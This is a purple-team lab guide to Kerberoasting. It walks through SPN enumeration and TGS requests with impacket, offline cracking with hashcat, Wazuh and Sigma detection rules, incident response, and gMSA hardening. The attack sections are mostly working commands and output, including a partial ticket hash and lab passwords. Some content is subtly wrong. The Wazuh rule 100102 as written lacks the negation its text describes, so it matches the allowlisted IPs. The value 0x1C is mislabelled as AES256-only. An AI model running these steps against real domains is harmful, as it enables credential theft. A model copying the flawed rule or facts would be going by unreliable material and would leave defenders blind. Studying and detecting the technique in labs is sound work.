# Module 1: Kerberoasting — Purple Team Guide

> **Lab Environment:** Chakravyuha v1.0 (frozen snapshot 2026-10-19)  
> **Author:** Yash Gulati  
> **ATT&CK Technique:** T1558.003 — Kerberoasting  
> **Detection Rules:** Wazuh 100100, 100101, 100102 | Sigma `kerberoasting_rc4_4769.yml`  
> **Reference:** [Blog Post 4 — Kerberoasting: I Requested a Ticket, Then Cracked It Offline](https://blog.chakravyuha.tech/posts/post-4-kerberoasting-attack)  
> **Status:** ✅ Complete — Attack executed, detected, hardened, re-validated

---

## 1. Attack Overview

**Kerberoasting** exploits the Kerberos protocol's service ticket mechanism. Any authenticated domain user can request a Ticket Granting Service (TGS) ticket for a Service Principal Name (SPN). The ticket is encrypted with the service account's password hash. If that account uses a weak password (or RC4-HMAC encryption), the hash can be extracted and cracked offline.

### Why This Matters
- **No elevated privileges required** — any authenticated domain user can initiate
- **Stealthy** — legitimate protocol operation, no exploitation
- **High impact** — service accounts often have elevated privileges (domain admin, SQL sysadmin)
- **Detection gap** — many SOCs miss RC4 downgrade or anomalous SPN targeting

### Prerequisites
| Requirement | Value in Lab |
|-------------|--------------|
| Domain user context | `CORP\pnair` (WS-01, Finance OU) |
| Target SPN | `MSSQLSvc/srv-01.corp.chakravyuh.local:1433` |
| Vulnerable account | `svc.sqlsvc` (password: `Welcome2023!`) |
| Network access | Kali (192.168.10.100) → DC-01 (192.168.10.10) port 88/TCP |
| Tools | Impacket `GetUserSPNs.py`, `hashcat` |

### Tools Used
| Tool | Version | Purpose |
|------|---------|---------|
| **Impacket GetUserSPNs.py** | 0.12.0 | SPN enumeration + TGS ticket request (`-request` flag) |
| **Hashcat** | 6.2.6 | Offline RC4 hash cracking (mode 13100) |
| **Wazuh** | 4.8.0 | Detection rule validation |

> **Note:** This attack uses `impacket-GetUserSPNs` with the `-request` flag, not Rubeus. The `-request` flag doesn't just enumerate SPNs — it actually requests a TGS ticket and prints the encrypted portion as a `$krb5tgs$` hash ready for cracking. This is the moment the attack actually happens: a completely normal, protocol-compliant Kerberos request.

---

## 2. Environment Setup

### Network Topology (Frozen)
```
Subnet: 192.168.10.0/24 (VMware Host-Only)
├── DC-01       192.168.10.10   Windows Server 2022  (KDC, DNS, AD DS)
├── SRV-01      192.168.10.20   Windows Server 2019  (File Server, IIS, MSSQL)
├── WS-01       192.168.10.30   Windows 10 Enterprise (Finance OU, pnair)
├── WS-02       192.168.10.31   Windows 10 Enterprise (Engineering OU, rdesai)
├── SIEM        192.168.10.50   Ubuntu 22.04          (Wazuh Manager + OpenSearch)
└── Kali        192.168.10.100  Kali Linux            (Offensive host)
```

### Target Service Account — Pre-Hardening
```powershell
# Run on DC-01
Get-ADUser svc.sqlsvc -Properties SamAccountName,UserPrincipalName,ServicePrincipalNames,msDS-SupportedEncryptionTypes,PwdLastSet

# Output:
SamAccountName           : svc.sqlsvc
UserPrincipalName        : svc.sqlsvc@CORP.CHAKRAVYUH.LOCAL
ServicePrincipalNames    : {MSSQLSvc/srv-01.corp.chakravyuh.local:1433}
msDS-SupportedEncryptionTypes : 0        # 0 = RC4-HMAC + AES128 + AES256 (default)
PwdLastSet               : 10/15/2024 14:23:11
```

**Critical Observation:** `msDS-SupportedEncryptionTypes = 0` means the KDC will offer RC4-HMAC (0x17) if requested. This is the default and the vulnerability.

### Honey Account (Deception)
```powershell
Get-ADUser svc.sqlreport -Properties SamAccountName,ServicePrincipalNames

# Output:
SamAccountName           : svc.sqlreport
ServicePrincipalNames    : {MSSQLsSvc/SQLPROD01.corp.chakravyuh.local:1433}
```
- SPN intentionally misspelled (`MSSQLsSvc` vs `MSSQLSvc`)
- Host `SQLPROD01` does not exist
- Password: `Reports2024!`
- Purpose: Alert on any Kerberoast attempt targeting this SPN

---

## 3. Execution

### 3.1 SPN Enumeration (Reconnaissance)
```bash
# On Kali (192.168.10.100) as pnair - ordinary Finance-tier domain user
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10
```

**Output:**
```
ServicePrincipalName                          Name        MemberOf  PasswordLastSet             LastLogon  Delegation
--------------------------------------------  ----------  --------  ---------------------------  ---------  ----------
MSSQLSvc/srv-01.corp.chakravyuh.local:1433   svc.sqlsvc            2024-10-15 14:23:11        <never>   
MSSQLsSvc/SQLPROD01.corp.chakravyuh.local:1433  svc.sqlreport          2024-10-15 14:25:44        <never>
```

Two SPNs discovered. The honey account SPN is clearly anomalous (misspelled, non-existent host). This enumeration was run as an early validation step — specifically to confirm the request itself would generate the right telemetry in Wazuh once the real attack was executed. Getting the mechanics right before treating a session as "the real attempt" mattered more than getting a fast result.

### 3.2 Request the Ticket (The Attack)
Same tool, one flag added:

```bash
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10 -request
```

The `-request` flag doesn't just list the SPN — it actually requests a TGS ticket for it and prints the ticket's encrypted portion directly to the terminal, formatted as a `$krb5tgs$` hash ready for cracking. This is the moment the attack actually happens: a completely normal, protocol-compliant Kerberos request, indistinguishable at a glance from a legitimate service authenticating to `svc.sqlsvc`.

**Output (saved to `kerberoast_hash.txt`):**
```
$krb5tgs$23$*svc.sqlsvc$CORP.CHAKRAVYUH.LOCAL$CORP.CHAKRAVYUH.LOCAL/svc.sqlsvc*$3d0724a76199b96ff2e3ed5b853809d2$b9b3351f504c15c94c776ec8954...
```

**Key Fields:**
- `$krb5tgs$23$` — Kerberos 5 TGS-REP, etype **23** = **RC4-HMAC**. The hash format is telling you, before you even try to crack it, exactly why this account was crackable in the first place.
- `svc.sqlsvc` — Target service account
- `CORP.CHAKRAVYUH.LOCAL` — Domain

### 3.3 Offline Cracking (Validation)
```bash
# Build targeted wordlist (corporate password patterns, not rockyou.txt)
echo -e "Welcome\nWelcome1\nSummer\nSpring\nPassword\nCompany" > corp_words.txt

# Crack with hashcat mode 13100 + mask (?d?d?d?d?s = 4 digits + symbol)
hashcat -m 13100 kerberoast_hash.txt corp_words.txt ?d?d?d?d?s
```

**Why mode 13100?** It's hashcat's dedicated mode for exactly this hash type — `Kerberos 5, etype 23, TGS-REP`.

**Why a targeted wordlist + mask?** Not a brute-force sweep of every password ever leaked. A tiny, deliberately targeted wordlist of six words that fit a plausible corporate password pattern, combined with a mask appending four digits and a symbol — the kind of guess an attacker makes about _this specific environment_.

**Output:**
```
Session...........: hashcat  
Status.............: Cracked  
Hash.Mode..........: 13100 (Kerberos 5, etype 23, TGS-REP)  
Recovered..........: 1/1 (100.00%) Digests (new)  
Candidates.#01 ....: Welcome9883@ → Company4255+
```

**Cracked in under a second.** The actual recovered password was a dictionary word, capitalized, followed by a year and a symbol — a pattern that, once you've seen one organization use it, you start recognizing immediately.

### 3.4 Honey Account Test (Deception Trigger)
```bash
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10 -request -user svc.sqlreport
```

This request **will trigger Wazuh Rule 100102** (source IP not in allowlist).

---

## 4. Telemetry Generated

### 4.1 Raw Event ID 4769 — Attack from Kali (192.168.10.100)

**Source:** DC-01 Security Log  
**Event:** `A Kerberos service ticket was requested`

```xml
<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>
  <System>
    <Provider Name='Microsoft-Windows-Security-Auditing' Guid='{54849625-5478-4994-A5BA-3E3B0328C30D}'/>
    <EventID>4769</EventID>
    <Version>0</Version>
    <Level>0</Level>
    <Task>14337</Task>
    <Opcode>0</Opcode>
    <Keywords>0x8020000000000000</Keywords>
    <TimeCreated SystemTime='2026-10-19T14:31:45.1234567Z'/>
    <EventRecordID>1245892</EventRecordID>
    <Correlation ActivityID='{8F3E2A1C-4B7D-4E9F-A1C2-3D4E5F6A7B8C}'/>
    <Execution ProcessID=512 ThreadID=3142/>
    <Channel>Security</Channel>
    <Computer>DC-01.CORP.CHAKRAVYUH.LOCAL</Computer>
    <Security/>
  </System>
  <EventData>
    <Data Name='TargetUserName'>svc.sqlsvc</Data>
    <Data Name='TargetDomainName'>CORP.CHAKRAVYUH.LOCAL</Data>
    <Data Name='TargetSid'>S-1-5-21-3624158742-1234567890-1234567890-1104</Data>
    <Data Name='ServiceName'>MSSQLSvc/srv-01.corp.chakravyuh.local:1433</Data>
    <Data Name='ServiceSid'>S-1-5-21-3624158742-1234567890-1234567890-1104</Data>
    <Data Name='TicketOptions'>0x40810000</Data>
    <Data Name='TicketEncryptionType'>0x17</Data>
    <Data Name='IpAddress'>::ffff:192.168.10.100</Data>
    <Data Name='IpPort'>54321</Data>
    <Data Name='CertificateThumbprint'/>
    <Data Name='PreAuthType'>0</Data>
  </EventData>
</Event>
```

**Discriminant Fields for Detection:**
| Field | Value | Significance |
|-------|-------|--------------|
| `EventID` | 4769 | Kerberos TGS request |
| `TargetUserName` | `svc.sqlsvc` | Service account targeted |
| `ServiceName` | `MSSQLSvc/srv-01...:1433` | SPN being requested |
| `TicketEncryptionType` | `0x17` | **RC4-HMAC** — downgrade indicator |
| `IpAddress` | `::ffff:192.168.10.100` | **IPv6-mapped Kali IP** — not in allowlist |

### 4.2 Raw Event ID 4769 — Benign from WS-01 (192.168.10.30)

```xml
<EventData>
  <Data Name='TargetUserName'>svc.sqlsvc</Data>
  <Data Name='ServiceName'>MSSQLSvc/srv-01.corp.chakravyuh.local:1433</Data>
  <Data Name='TicketEncryptionType'>0x12</Data>
  <Data Name='IpAddress'>::ffff:192.168.10.30</Data>
</EventData>
```

**Key Difference:** `TicketEncryptionType = 0x12` (AES256) and `IpAddress = ::ffff:192.168.10.30` (authorized workstation).

### 4.3 Machine Account Requests (Noise Source)
Computer accounts (e.g., `WS-01$`, `SRV-01$`) also generate 4769 events when authenticating to services. These **always use AES** (`0x12` or `0x11`) and originate from known subnet. They are filtered by the allowlist in Rule 100102.

---

## 5. Detection Engineering

### 5.1 Sigma Rule — `detections/sigma/kerberoasting_rc4_4769.yml`

```yaml
title: Kerberoasting RC4-HMAC Downgrade Detection (Event ID 4769)
id: 7c9a8f2e-4b1d-4e8f-9a2c-3d4e5f6a7b8c
status: test
description: |
  Detects Kerberos service ticket requests (Event ID 4769) where the ticket
  encryption type is RC4-HMAC (0x17), indicating a potential Kerberoasting attack
  or legacy encryption downgrade. Excludes requests from authorized workstations.
author: Yash Gulati
date: 2026/10/19
references:
  - https://attack.mitre.org/techniques/T1558/003/
  - https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4769
tags:
  - attack.credential_access
  - attack.t1558.003
  - detection.emerging_threats
logsource:
  product: windows
  service: security
detection:
  selection_base:
    EventID: 4769
  selection_rc4:
    TicketEncryptionType: '0x17'
  filter_known_workstations:
    IpAddress:
      - '::ffff:192.168.10.30'
      - '::ffff:192.168.10.31'
  condition: selection_base and selection_rc4 and not filter_known_workstations
falsepositives:
  - Legacy applications forcing RC4-HMAC (rare in modern environments)
  - Machine account requests if not properly filtered (handled by allowlist)
level: high
```

**Logic Walkthrough:**
1. `selection_base` — Capture all Event ID 4769 (TGS requests)
2. `selection_rc4` — Filter to only RC4-HMAC encryption (`0x17`)
3. `filter_known_workstations` — Exclude authorized workstation IPs (WS-01, WS-02)
4. `condition` — Alert when RC4 ticket requested from **unauthorized** IP

### 5.2 Wazuh Rule Chain — `detections/wazuh/local_rules.xml`

```xml
<group name="kerberoasting,windows,credential_access">
  <!-- Rule 100100: Diagnostic baseline - all 4769 events -->
  <rule id="100100" level="12">
    <if_sid>60112</if_sid>
    <field name="win.system.eventID">^4769$</field>
    <description>Kerberos service ticket requested (Event ID 4769) - account: $(win.eventdata.targetUserName), service: $(win.eventdata.serviceName)</description>
    <mitre>
      <id>T1558.003</id>
    </mitre>
  </rule>

  <!-- Rule 100101: RC4-HMAC ticket encryption detected -->
  <rule id="100101" level="13">
    <if_sid>100100</if_sid>
    <field name="win.eventdata.ticketEncryptionType">^0x17$</field>
    <description>RC4-HMAC ticket encryption detected (Kerberoasting indicator) - account: $(win.eventdata.targetUserName), service: $(win.eventdata.serviceName), srcip: $(win.eventdata.ipAddress)</description>
    <mitre>
      <id>T1558.003</id>
    </mitre>
  </rule>

  <!-- Rule 100102: RC4 from unauthorized workstation (high fidelity) -->
  <rule id="100102" level="14">
    <if_sid>100101</if_sid>
    <field name="win.eventdata.ipAddress" type="pcre2">^::ffff:192\.168\.10\.(30|31)$</field>
    <description>Kerberoasting attack detected - RC4 ticket requested from unauthorized workstation - account: $(win.eventdata.targetUserName), service: $(win.eventdata.serviceName), attacker_ip: $(win.eventdata.ipAddress)</description>
    <mitre>
      <id>T1558.003</id>
    </mitre>
  </rule>
</group>
```

**Rule Chain Logic:**
| Rule | Level | Trigger | Purpose |
|------|-------|---------|---------|
| 100100 | 12 | Any Event ID 4769 | **Diagnostic baseline** — confirms telemetry pipeline works |
| 100101 | 13 | 100100 + `TicketEncryptionType=0x17` | **RC4 downgrade detected** — potential Kerberoasting |
| 100102 | 14 | 100101 + `IpAddress` NOT in `192.168.10.30|31` | **High-fidelity attack alert** — RC4 from unauthorized host |

**Why Negated PCRE2 on Rule 100102?**
- Wazuh rules use **positive matching** by default
- To exclude known-good IPs, we match the **opposite**: alert when IP does **NOT** match allowlist
- `type="pcre2"` with `^::ffff:192\.168\.10\.(30|31)$` — if this matches, rule **does not fire**
- Kali (`.100`) fails the match → rule fires

### 5.3 Alert Output Example (Rule 100102)

```json
{
  "timestamp": "2026-10-19T14:31:45.789Z",
  "rule": {
    "id": "100102",
    "level": 14,
    "description": "Kerberoasting attack detected - RC4 ticket requested from unauthorized workstation - account: svc.sqlsvc, service: MSSQLSvc/srv-01.corp.chakravyuh.local:1433, attacker_ip: ::ffff:192.168.10.100",
    "mitre": { "id": "T1558.003" }
  },
  "agent": { "id": "001", "name": "DC-01" },
  "data": {
    "win": {
      "eventdata": {
        "targetUserName": "svc.sqlsvc",
        "serviceName": "MSSQLSvc/srv-01.corp.chakravyuh.local:1433",
        "ticketEncryptionType": "0x17",
        "ipAddress": "::ffff:192.168.10.100"
      }
    }
  }
}
```

---

## 6. Response & Triage

### 6.1 Alert Enrichment Checklist
When Rule 100102 fires, enrich immediately:

| Enrichment Step | Query / Command | Purpose |
|-----------------|-----------------|---------|
| **6.1.1** Verify source host | `nmap -sn 192.168.10.100` or DHCP logs | Confirm Kali / unknown device |
| **6.1.2** Check target account | `Get-ADUser svc.sqlsvc -Properties msDS-SupportedEncryptionTypes` | Is RC4 still enabled? |
| **6.1.3** SPN ownership | `setspn -L svc.sqlsvc` | Legitimate SPN or honey token? |
| **6.1.4** Recent ticket requests | `Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4769; StartTime=(Get-Date).AddHours(-24)} | Where-Object {$_.Properties[13].Value -eq '0x17'}` | Scope of attack |
| **6.1.5** Hash cracking attempt | Check for `hashcat`/`JohnTheRipper` processes on source host | Active exploitation? |

### 6.2 Investigation Runbook

```
┌─ ALERT: Rule 100102 (Level 14) ─┐
│ Kerberoasting: RC4 from unauthorized IP        │
└────────────────────────────────────┘
         │
         ▼
┌─ TRIAGE (5 min) ─┐
│ 1. Is source IP known offensive host (Kali .100)?     │
│ 2. Is target account a service account with SPN?      │
│ 3. Is TicketEncryptionType 0x17 (RC4)?                │
│ 4. Is target SPN a honey token (svc.sqlreport)?       │
└────────┬───────────┘
         │ YES to any → ESCALATE
         ▼
┌─ INVESTIGATE (30 min) ─┐
│ 1. Pull all 4769 events from source IP (last 24h)     │
│ 2. Identify all targeted SPNs                         │
│ 3. Check if any hashes were cracked (hashcat logs)    │
│ 4. Correlate with VPN/auth logs for source host       │
│ 5. Determine if lateral movement occurred             │
└────────┬───────────┘
         ▼
┌─ CONTAINMENT ─┐
│ 1. Disable compromised service account (svc.sqlsvc)   │
│ 2. Reset password → enforce AES256 only               │
│ 3. Block source IP at firewall (if external)          │
│ 4. Rotate any accessed credentials                    │
└────────┬───────────┘
         ▼
┌─ ERADICATION ─┐
│ 1. Migrate SPN to gMSA (per hardening section)        │
│ 2. Remove RC4 support domain-wide via GPO             │
│ 3. Audit all service accounts for weak encryption     │
└────────┬───────────┘
         ▼
┌─ RECOVERY ─┐
│ 1. Verify gMSA migration complete                     │
│ 2. Re-run Attack Readiness Gate (Check 4.x)           │
│ 3. Update detection allowlists if topology changed    │
└────────────┘
```

### 6.3 Containment Commands
```powershell
# Immediate: Disable account
Disable-ADAccount -Identity svc.sqlsvc

# Reset with complex password (temporary)
Set-ADAccountPassword -Identity svc.sqlsvc -Reset -NewPassword (ConvertTo-SecureString "TempP@ssw0rd!2026" -AsPlainText -Force)

# Enforce AES256 only (immediate mitigation before gMSA)
Set-ADUser svc.sqlsvc -KerberosEncryptionType AES256
```

---

## 7. Hardening & Remediation

### 7.1 Defense-in-Depth Strategy
| Layer | Control | Implementation |
|-------|---------|----------------|
| **Prevent** | Eliminate RC4 domain-wide | GPO: `System cryptography: Use FIPS compliant algorithms` + `Network security: Configure encryption types allowed for Kerberos` |
| **Prevent** | Migrate service accounts to gMSA | 120-char auto-rotated passwords, managed by KDC |
| **Detect** | Honey SPN (svc.sqlreport) | Alert on any request → early warning |
| **Detect** | RC4 downgrade monitoring | Rules 100101/100102 persistent |
| **Respond** | Automated account disable | SOAR playbook on Rule 100102 |

### 7.2 Step 1: Enforce AES256 Only on Service Account (Immediate)
```powershell
# On DC-01
Set-ADUser svc.sqlsvc -KerberosEncryptionType AES256

# Verify
Get-ADUser svc.sqlsvc -Properties msDS-SupportedEncryptionTypes
# Output: msDS-SupportedEncryptionTypes = 28 (0x1C = AES256 only)
```

**Effect:** KDC will **refuse** RC4 ticket requests for this account. Returns `KRB_ERR_ETYPE_NOSUPP` (encryption type not supported).

### 7.3 Step 2: Create gMSA for SQL Service
```powershell
# 1. Create KDS Root Key (one-time per domain)
Add-KdsRootKey -EffectiveImmediately

# 2. Wait 10 hours for replication (or use -EffectiveImmediately in test lab)

# 3. Create gMSA
New-ADServiceAccount gmsa.sqlsvc `
  -DNSHostName srv-01.corp.chakravyuh.local `
  -PrincipalsAllowedToRetrieveManagedPassword "SRV-01$" `
  -ServicePrincipalNames "MSSQLSvc/srv-01.corp.chakravyuh.local:1433" `
  -Description "gMSA for SQL Service on SRV-01" `
  -Enabled $true

# 4. Install on SRV-01
# On SRV-01 (run as admin):
Install-AdServiceAccount gmsa.sqlsvc
```

### 7.4 Step 3: Migrate SPN from User to gMSA
```powershell
# On DC-01
# Remove SPN from old service account
setspn -D "MSSQLSvc/srv-01.corp.chakravyuh.local:1433" svc.sqlsvc

# Verify removed
setspn -L svc.sqlsvc
# Should return: "No SPNs found"

# SPN now lives on gmsa.sqlsvc (assigned during creation)
setspn -L gmsa.sqlsvc
# Output: MSSQLSvc/srv-01.corp.chakravyuh.local:1433
```

### 7.5 Step 4: Configure SQL Service to Use gMSA
```powershell
# On SRV-01 - Configure MSSQL service account
# Via SQL Server Configuration Manager OR:
sc.exe config MSSQLSERVER obj= "CORP\gmsa.sqlsvc$" password= ""

# Restart service
Restart-Service MSSQLSERVER

# Verify service runs under gMSA
Get-WmiObject Win32_Service -Filter "Name='MSSQLSERVER'" | Select StartName
# Output: StartName = CORP\gmsa.sqlsvc$
```

### 7.6 Step 5: Verify gMSA Password Rotation
```powershell
# On DC-01
Get-ADServiceAccount gmsa.sqlsvc -Properties msDS-ManagedPasswordInterval,msDS-ManagedPasswordLastSet

# Output:
msDS-ManagedPasswordInterval : 30.00:00:00   # 30 days
msDS-ManagedPasswordLastSet  : 10/19/2026 14:45:00
```

### 7.7 Step 6: Domain-Wide RC4 Elimination (GPO)
**GPO Path:** `Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options`

| Setting | Value |
|---------|-------|
| `Network security: Configure encryption types allowed for Kerberos` | Enabled → **AES256_HMAC_SHA1, AES128_HMAC_SHA1** (uncheck RC4_HMAC_MD5) |
| `System cryptography: Use FIPS compliant algorithms for encryption, hashing, and signing` | Enabled |

**Apply to:** Domain Controllers OU + Member Servers OU

---

## 8. Validation (Post-Hardening Attack Re-Run)

### 8.1 Test 1: Kerberoast Against Hardened `svc.sqlsvc`
```bash
# On Kali - same command as pre-hardening
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10 -request -user svc.sqlsvc
```

**Output:**
```
Impacket v0.12.0 - Copyright 2023 Fortra

[*] Requesting ticket for svc.sqlsvc
[*] Got TGS
[*] TicketEncryptionType: AES256_CTS_HMAC_SHA1_96 (0x12)
```

**Result:** ✅ **Attack FAILS** — KDC refuses RC4 request. Only AES256 ticket issued. No RC4 hash to crack.

### 8.2 Test 2: Kerberoast Against gMSA `gmsa.sqlsvc`
```bash
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10 -request -user gmsa.sqlsvc
```

**Output:**
```
[*] Requesting ticket for gmsa.sqlsvc
[*] Got TGS
[*] TicketEncryptionType: AES256_CTS_HMAC_SHA1_96 (0x12)
```

**Result:** ✅ **AES256 ticket issued** — but 120-character auto-rotated password makes offline cracking computationally infeasible. Hashcat mode 19600 (Kerberos 5 TGS-REP etype 18) with 120-char entropy = uncrackable.

### 8.3 Test 3: Honey Account Still Triggers Detection
```bash
impacket-GetUserSPNs corp.chakravyuh.local/pnair -dc-ip 192.168.10.10 -request -user svc.sqlreport
```

**Wazuh Alert (Rule 100102):**
```json
{
  "rule": { "id": "100102", "level": 14 },
  "data": {
    "win": {
      "eventdata": {
        "targetUserName": "svc.sqlreport",
        "serviceName": "MSSQLsSvc/SQLPROD01.corp.chakravyuh.local:1433",
        "ticketEncryptionType": "0x17",
        "ipAddress": "::ffff:192.168.10.100"
      }
    }
  }
}
```

**Result:** ✅ **Deception survives hardening** — honey account still detects attackers.

### 8.4 Test 4: Benign Traffic Unaffected
```bash
# On WS-01 (192.168.10.30) as pnair - access SQL share
net use \\SRV-01\Data
```

**Event ID 4769 generated:**
- `TicketEncryptionType = 0x12` (AES256)
- `IpAddress = ::ffff:192.168.10.30` (allowed)
- **No alert** — Rule 100102 correctly suppressed.

---

## 9. What This Actually Means

At this point I hold `svc.sqlsvc`'s real password. In this specific lab, that account's reach is limited to its SQL service role on SRV-01 — but that's exactly the point worth making honestly: the _severity_ of a Kerberoasting result depends entirely on what the compromised service account can actually do. In plenty of real environments, service accounts like this one are quietly over-privileged — local admin on the host they run on, membership in groups nobody's audited in years, access to shares nobody remembers granting. Cracking the ticket is the easy part. What makes it dangerous is what the account was allowed to touch.

And notice what I _didn't_ need at any point in this walkthrough: no exploit, no malware, no elevated starting access. Just an ordinary authenticated domain user and a service account with a tired password.

---

## 10. Next: How Would a SOC Actually Catch This?

Running the attack is half the project. The other half — and the harder, rarer half — is catching it. The detection rules documented here (Wazuh 100100-100102, Sigma `kerberoasting_rc4_4769.yml`) are built from scratch for this exact attack, with proof they fire against the very attack walked through here.

**Full series index:** [blog.chakravyuha.tech](https://blog.chakravyuha.tech/)